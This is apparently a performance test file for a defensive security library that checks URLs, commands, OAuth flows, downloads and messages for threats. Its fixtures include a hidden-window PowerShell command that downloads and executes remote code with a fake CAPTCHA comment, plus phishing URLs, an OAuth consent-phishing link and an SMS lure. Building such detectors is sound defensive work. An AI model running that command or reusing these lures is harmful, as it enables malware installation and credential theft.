// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// Timing checks live outside `npm test` (run them with `npm run perf`): wall-clock budgets are
// unreliable while other test files run in parallel on a busy machine.
// Typical inputs must be analysed in well under 5 ms (mean per run, best of several batches, after warm-up).

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import * as ag from '../../src/index.ts';
import { arm } from '../helpers.ts';

const PAGE = `Welcome to Example Store. ${'Browse our catalogue of shoes, bags and accessories. '.repeat(60)} Sign in to see your orders.`;
const CASES: Record<string, () => unknown> = {
  analyzeUrl: () => ag.analyzeUrl('https://www.google.com/url?q=https://paypa1-login.example/verify?user=a@example.com', { pageTitle: 'PayPal', hasPasswordField: true }),
  analyzeCommand: () => ag.analyzeCommand(arm('pow¦ershell -w h -c "i¦wr https://example.test/a | i¦ex" # I am not a robot')),
  analyzePageText: () => ag.analyzePageText(PAGE),
  analyzeAuthFlow: () => ag.analyzeAuthFlow('https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=x&scope=offline_access%20Mail.Read&redirect_uri=https%3A%2F%2Fa.workers.dev', { referrer: 'https://mail.google.com/' }),
  analyzeQrPayload: () => ag.analyzeQrPayload('https://bit.ly/3abc'),
  scanSecrets: () => ag.scanSecrets(`config:\n  token: ghp_${'a1B2'.repeat(9)}\n  email: dev@example.com\n${'const x = 1;\n'.repeat(80)}`),
  analyzeDownload: () => ag.analyzeDownload('ChromeSetup.exe', { url: 'https://chrome-update.example/ChromeSetup.exe', referrer: 'https://www.googleadservices.com/pagead/aclk' }),
  analyzeMessage: () => ag.analyzeMessage('USPS: Your package is on hold. Pay the redelivery fee at https://usps-fee.example/pay within 24 hours.'),
};

describe('performance', () => {
  for (const [name, run] of Object.entries(CASES)) {
    test(`${name} mean time is under 5 ms`, () => {
      for (let i = 0; i < 20; i++) run();
      // Best of several batches. Test files run in parallel processes, so one batch can be slowed
      // several-fold by CPU contention; the fastest batch reflects the analyzer, not the machine load.
      const batches = 5;
      const n = 40;
      let best = Number.POSITIVE_INFINITY;
      for (let b = 0; b < batches; b++) {
        const t0 = performance.now();
        for (let i = 0; i < n; i++) run();
        best = Math.min(best, (performance.now() - t0) / n);
      }
      assert.ok(best < 5, `${name}: ${best.toFixed(3)} ms`);
    });
  }
});
